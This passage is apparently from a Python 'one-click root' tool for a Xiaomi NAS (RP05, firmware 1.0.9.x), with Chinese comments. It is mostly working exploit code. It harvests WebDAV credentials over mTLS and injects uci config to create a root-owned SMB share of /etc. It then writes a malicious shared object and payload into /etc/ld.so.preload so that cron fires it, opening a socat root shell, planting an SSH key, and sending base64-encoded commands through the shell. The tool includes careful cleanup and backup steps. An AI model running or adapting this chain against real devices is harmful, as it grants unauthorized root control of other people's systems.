            ) % (staging, " && ".join(checks), _smb_removal_chain(section, uid))


def _cleanup_via_shell(args, disarm):
    """经 socat root shell 真正执行清理（成功与失败路径均调用）。
    自身绝不抛异常（OSError/TimeoutExpired 等一律捕获降级），失败降级链：
    ① 写完整命令到本地 cleanup-<ip>.sh 并打印路径（用户可经 SMB 上传执行）
    ② 打印完整手动命令（不截断）。
    Windows 上不依赖 wsl/nc：直接对 shell 端口裸 socket 喂命令。"""
    try:
        if tcp_open(args.ip, args.shell_port, timeout=3):
            b64 = base64.b64encode(disarm.encode()).decode()
            feed = "echo %s | base64 -d | bash" % b64
            out = ""
            try:
                s = socket.create_connection((args.ip, args.shell_port), timeout=10)
                try:
                    s.settimeout(30)
                    s.sendall((feed + "\nexit\n").encode())
                    chunks = []
                    while True:
                        try:
                            d = s.recv(65536)
                        except socket.timeout:
                            break
                        if not d:
                            break
                        chunks.append(d)
                    out = b"".join(chunks).decode("utf-8", "replace")
                finally:
                    s.close()
                if "CLEAN_OK" in out:
                    log("ok", "清理完成（CLEAN_OK：清理命令各步骤全部成功）")
                    return
                if "SMB_CLEAN_SKIP" in out:
                    log("warn", "SMB 配置已变化或不再属于本次运行；保留账号和共享，跳过删除")
            except OSError as exc:
                log("warn", "清理执行异常（%s），降级到手动方式" % type(exc).__name__)
        _dump_manual_cleanup(args, disarm)
    except Exception as exc:  # 清理自身绝不能成为崩溃点
        log("warn", "清理流程异常（%s），请手动执行" % type(exc).__name__)
        _dump_manual_cleanup(args, disarm)


def _dump_manual_cleanup(args, disarm):
    """完整清理命令落地：写本地 cleanup-<ip>.sh（用户可经 SMB root 共享上传后 bash 执行），
    并全量打印（不截断）。"""
    try:
        script = "#!/bin/sh\n# xiaomi-nas-root-tool cleanup for %s\n%s\n" % (args.ip, disarm)
        local = "cleanup-%s.sh" % args.ip
        with open(local, "w", newline="\n") as f:
            f.write(script)
        log("warn", "自动清理不可用；完整清理命令已写入 %s（可经 SMB root 共享上传到 /etc 后执行）" % local)
    except OSError:
        pass
    print()
    log("warn", "手动清理命令（完整，任一 root 通道执行）：")
    print("    " + disarm)


def _owned_smb_id(nas, username, password):
    """失败路径上找回本次账号的真实槽位：凭本次随机口令精确匹配读回记录，
    而非沿用计划槽位（固件可能分配另一槽）。查询失败或找不到返回 None，
    退回计划槽位时清理的指纹门仍会兜底。"""
    try:
        accounts = _smb_accounts(nas)
    except SmbSetupError:
        return None
    for smb_id, entry in accounts.items():
        if entry["username"] == username and entry["password"] == password:
            return smb_id
    return None


def _die_smb_setup(args, nas, exc):
    """步骤②失败出口（F2）：带着归属上下文尽力清理，临时口令必须交代清楚。"""
    ctx = exc.cleanup
    if ctx is None:
        die(str(exc))
    if ctx[0] == "staging":
        staging = shlex.quote("/home/u%s/pool0/data/%s" % (nas.uid, ctx[1]))
        _cleanup_via_shell(args, "rm -rf %s && echo CLEAN_OK || echo SMB_CLEAN_FAILED" % staging)
        die("%s（未创建任何 SMB 账号；本次新建暂存目录的清除命令已输出）" % exc)
    _, weird_name, planned_id, password = ctx
    smb_id = _owned_smb_id(nas, "u" + nas.uid, password) or planned_id
    log("warn", "本次临时账号 u%s 口令（清理或经 App 管理该账号时需要）: %s" % (nas.uid, password))
    _cleanup_via_shell(args, _disarm_setup(nas.uid, weird_name, smb_id, password))
    die("%s（注入共享可能已布防：root shell 不可用时见 cleanup-%s.sh；"
        "也可在小米 App/网页端的 SMB 账号管理中直接删除 u%s）" % (exc, args.ip, nas.uid))


def _cleanup_leftover_account(nas):
    """--cleanup：删除本 UID 遗留的临时 SMB 账号（无需 root、无需恢复出厂）。
    只删 u<uid> 名下、共享路径恰为 /etc 的记录——这是本工具唯一的创建形态；
    主账号等其他记录不匹配即跳过。固件 del_samba_account 会同步删除 pdbedit
    账号、sambau<uid> 系统用户、uci 配置与共享并重启 smbd。"""
    username = "u" + nas.uid
    accounts = _smb_accounts(nas)
    removed = []
    for smb_id, entry in accounts.items():
        if entry["username"] != username or entry["share_dir"] != ["/etc"]:
            log("info", "ID=%s (%s → %s) 不属于本工具的临时共享，跳过"
                % (smb_id, entry["username"], entry["share_dir"]))
            continue
        _smb_call(nas, "del_samba_account", {"id": int(smb_id)}, timeout=120)
        removed.append(smb_id)
        log("ok", "已删除临时 SMB 账号 %s（ID=%s，含注入共享与 samba%s 系统用户）"
            % (username, smb_id, nas.uid))
    if not removed:
        log("ok", "没有找到 %s 名下共享路径为 /etc 的临时账号，无需清理" % username)
    else:
        log("ok", "清理完成；如 /pool0/data 下仍有首行为 30 个 M 的怪名暂存目录，"
                  "可经 App 文件管理删除（名字见上次运行日志）")


def main():
    ap = argparse.ArgumentParser(description="Xiaomi NAS one-click root (RP05, fw 1.0.9.x)")
    ap.add_argument("ip")
    ap.add_argument("--uid", default=None, help="mi UID digits (default: parsed from cert)")
    ap.add_argument("--cert-dir", default=None, help="client cert dir (auto-searched by default)")
    ap.add_argument("--shell-port", type=int, default=SHELL_PORT)
    ap.add_argument("--cleanup", action="store_true",
                    help="只删除本 UID 遗留的临时 SMB 账号（/etc 共享、口令无关），不尝试获取 root")
    args = ap.parse_args()

    log("step", "定位客户端证书")
    cert_dir = find_cert_dir(args.cert_dir)
    if not cert_dir:
        die("cert dir not found; pass --cert-dir (App 安装目录下 minasCert)")
    log("ok", cert_dir)

    nas = Nas(args.ip, cert_dir)
    if args.uid:
        nas.uid = args.uid
    log("ok", "uid=%s sn=%s" % (nas.uid, nas.sn))

    if args.cleanup:
        log("step", "清理遗留临时 SMB 账号")
        try:
            _cleanup_leftover_account(nas)
        except SmbSetupError as exc:
            die(str(exc))
        return

    # ---------- 本地预检（在 NAS 端任何资源创建之前完成）----------
    # keystone/ssh-keygen 缺失以前在步骤②之后才暴露：临时账号与注入共享已建成，
    # die 不交代口令也不清理。提前到零失败态阶段，杜绝这一类裸奔路径。
    keyp = ssh_key_path()
    pubkey = open(keyp + ".pub").read().strip()
    so_local = os.path.join(os.path.dirname(os.path.abspath(__file__)), "pwn_trigger.so")
    build_trigger_so(so_local)
    log("ok", "预检通过：ssh 密钥就绪，触发 .so 已组装（%d bytes，keystone 可用）"
        % os.path.getsize(so_local))

    # ---------- ① get WebDAV creds ----------
    log("step", "mTLS 获取 WebDAV 凭据 (get_pool_info)")
    try:
        j = nas.json_body(nas.https("/cgi-bin/luci/filemgr/get_pool_info", {"selector": ["webDAV"]}))
    except OSError as exc:
        die("get_pool_info 网络异常（%s）" % exc)
    wd = (j.get("data") or {}).get("webDAV") or {}
    if not wd.get("username"):
        die("get_pool_info failed: %s" % j)
    auth = "Basic " + base64.b64encode(("%s:%s" % (wd["username"], wd["password"])).encode()).decode()
    log("ok", "webdav user=%s port=%s (密码不显示)" % (wd["username"], wd.get("port")))

    # ---------- ② uci heredoc injection → root share ----------
    log("step", "uci 注入: 建立 force user=root 的 /etc SMB 共享")
    try:
        smb_id, weird_name, smb_password = _setup_smb_share(nas, auth)
    except SmbSetupError as exc:
        _die_smb_setup(args, nas, exc)
    log("ok", "SMB /etc share configured as user u%s (ID=%s)" % (nas.uid, smb_id))

    # ---------- ③ preload trigger ----------
    log("step", "写入 /etc/ld.so.preload + 触发 .so (cron 每分钟生效)")

    # /etc 写入走 SMB root 共享（WebDAV 路由层拒绝 /etc，实测 451）。
    # 固件 set_samba_account 会按新路径 /etc 把共享名改成 etc-<uid>。
    share = "\\\\%s\\etc-%s" % (args.ip, nas.uid)

    # 覆盖布防前必须先读回原 /etc/ld.so.preload（F1）：读失败即不确定原状，
    # 宁可中止也不盲覆盖；非空则先备份并读回校验，触发与清理走恢复而非删除。
    try:
        preload_orig = _smb_read_file(share, "ld.so.preload", smb_password)
    except OSError as exc:
        log("warn", "本次临时账号 u%s 口令（排查/清理或经 App 管理该账号时需要）: %s"
            % (nas.uid, smb_password))
        _cleanup_via_shell(args, _disarm_command(nas.uid, weird_name, smb_id, smb_password, "keep"))
        die("read /etc/ld.so.preload failed: %s（原状未确认，不覆盖布防）" % exc)
    bak_name = None
    if preload_orig and preload_orig.strip():
        bak_name = "ld.so.preload.bak-" + secrets.token_hex(4)
        try:
            _smb_write_file(share, bak_name, preload_orig, smb_password)
            if _smb_read_file(share, bak_name, smb_password) != preload_orig:
                raise OSError("备份读回内容与原文件不一致")
        except OSError as exc:
            log("warn", "本次临时账号 u%s 口令: %s" % (nas.uid, smb_password))
            _cleanup_via_shell(args, _disarm_command(nas.uid, weird_name, smb_id, smb_password, "keep", bak_name))
            die("备份原 /etc/ld.so.preload 失败: %s（原文件未动，中止布防）" % exc)
        log("ok", "原 ld.so.preload 非空（%d bytes），已备份为 /etc/%s；触发与清理将恢复原文件"
            % (len(preload_orig), bak_name))

    payload = _payload_script(pubkey, args.shell_port, bak_name)
    disarm_armed = _disarm_command(nas.uid, weird_name, smb_id, smb_password,
                                   "restore" if bak_name else "remove", bak_name)
    try:
        _smb_write_file(share, ".rootpwn.sh", payload.encode(), smb_password)
        _smb_write_file(share, "pwn.so", open(so_local, "rb").read(), smb_password)
        log("ok", "payload + .so written to /etc (SMB root share)")
    except OSError as exc:
        # 中途失败：共享已建，必须清理后再 die（此阶段 preload 未布防，keep 模式不触碰）
        log("warn", "本次临时账号 u%s 口令: %s" % (nas.uid, smb_password))
        _cleanup_via_shell(args, _disarm_command(nas.uid, weird_name, smb_id, smb_password, "keep", bak_name))
        die("SMB write to %s failed: %s (net use %s /user:u%s %s 手动挂载排查)"
            % (share, exc, share, nas.uid, smb_password))
    try:
        _smb_write_file(share, "ld.so.preload", b"/etc/pwn.so\n", smb_password)
    except OSError as exc:
        log("warn", "本次临时账号 u%s 口令: %s" % (nas.uid, smb_password))
        _cleanup_via_shell(args, disarm_armed)
        die("arm ld.so.preload failed: %s" % exc)
    log("ok", "ld.so.preload armed — waiting for cron (≤75s)")

    # 触发判据只认 socat 端口：22 端口可能因设备原有 dropbear.socket 已激活而误报
    t0 = time.time()
    got = False
    while time.time() - t0 < 90:
        if tcp_open(args.ip, args.shell_port):
            got = True
            break
        time.sleep(3)

    if not got:
        # 触发失败也必须清理（preload 永久布防会让全机动态进程反复加载；
        # restore 模式下这一步同时把原 preload 恢复回去）
        _cleanup_via_shell(args, disarm_armed)
        die("trigger did not fire in 90s (socat port %d not open); cleanup attempted. "
            "若 22 端口已开或 /etc/.rootpwn.log 有新记录，说明触发实际成功、仅设备缺少 socat——"
            "此时公钥已注入，可走 SSH 认证通道" % args.shell_port)

    log("step", "验证 root 通道")
    ok22 = tcp_open(args.ip, 22)
    ok23 = tcp_open(args.ip, args.shell_port)
    log("ok" if ok22 else "warn", "SSH 22: %s (dropbear exec bug 可致命令无输出, 认证可用)" % ("OPEN" if ok22 else "closed"))
    log("ok" if ok23 else "warn", "root shell %d: %s" % (args.shell_port, "OPEN" if ok23 else "closed"))

    # 成功后真正执行清理（经已就绪的 root shell；有备份时同时恢复原 preload）
    _cleanup_via_shell(args, disarm_armed)

    print()
    print("\033[1m✅ root 获取完成\033[0m")
    print("   root shell:  nc %s %d   (或 wsl: wsl bash -c 'nc %s %d')" % (args.ip, args.shell_port, args.ip, args.shell_port))
    print("   SSH:        ssh -i %s root@%s   (公钥已注入; dropbear exec bug 下认证可用)" % (keyp, args.ip))
    print("   会话性质:   未做重启持久化——socat shell 与 dropbear.socket 重启后消失;")
    print("               清理已尝试（结果以清理日志为准）。注意:/etc/dropbear/")
    print("               authorized_keys 与 /home/rootx/.ssh/authorized_keys 中的公钥保留(SSH")
    print("               认证通道重启后仍可用), 如需彻底移除: 删除这两个文件并把 passwd 中")
    print("               root 的 home 改回 /root")
    if bak_name:
        print("               原 /etc/ld.so.preload 备份 %s 已随清理恢复（结果以清理日志为准）" % bak_name)


if __name__ == "__main__":
    main()
